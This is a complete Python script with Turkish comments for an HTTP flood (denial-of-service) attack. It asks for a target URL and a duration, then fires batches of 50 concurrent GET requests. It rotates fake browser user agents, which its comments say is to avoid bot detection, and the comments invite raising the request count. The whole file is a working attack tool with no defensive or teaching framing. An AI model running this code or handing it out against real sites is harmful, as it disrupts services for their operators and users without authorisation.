import asyncio
import aiohttp
import random
import time
import sys

# Sahte Tarayıcı Agentleri (Bot olarak algılanmaması için)
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 Edg/121.0.0.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
]

async def send_request(session, url):
    """Tek bir HTTP isteği gönderir."""
    headers = {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
        "Cache-Control": "max-age=0",
    }
    
    try:
        async with session.get(url, headers=headers, timeout=aiohttp.ClientTimeout(total=5)) as response:
            # Yanıtı okumak zorunda değiliz, sadece bağlantıyı açıyoruz ve kapatıyoruz.
            # Bu, sunucuyu meşgul eder.
            pass
    except Exception:
        pass

async def start_attack(url, duration_seconds):
    """Saldırıyı başlatır."""
    print(f"[+] Hedef: {url}")
    print(f"[+] Süre: {duration_seconds} saniye")
    print("[+] Saldırı başlatılıyor... (Durdurmak için Ctrl+C'e basın)")
    
    start_time = time.time()
    request_count = 0
    
    # aiohttp oturumu oluşturuluyor
    async with aiohttp.ClientSession() as session:
        while True:
            current_time = time.time()
            if current_time - start_time >= duration_seconds:
                break
            
            # Aynı anda birçok istek göndermek için asyncio.gather kullanıyoruz.
            # Burada 50 istek aynı anda gönderiyoruz. İhtiyacınıza göre bu sayıyı artırabilirsiniz.
            tasks = [send_request(session, url) for _ in range(50)]
            await asyncio.gather(*tasks)
            
            request_count += 50
            
            # Ekranı temizle ve bilgi ver (isteğe bağlı)
            # print(f"[+] Gönderilen İstek: {request_count}")

def main():
    # Kullanıcıdan giriş al
    target_url = input("Hedef URL'yi girin (örnek: http://192.168.1.100): ").strip()
    if not target_url:
        print("[-] URL boş bırakılamaz.")
        return
        
    try:
        duration = float(input("Kaç saniye süreyle atış yapılsın? : ").strip())
    except ValueError:
        print("[-] Geçerli bir sayı girin.")
        return

    if duration <= 0:
        print("[-] Süre 0'dan büyük olmalıdır.")
        return

    # Saldırıyı başlat
    asyncio.run(start_attack(target_url, duration))
    
    print("\n[+] Saldırı tamamlandı.")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[-] İşlem kullanıcı tarafından durduruldu.")

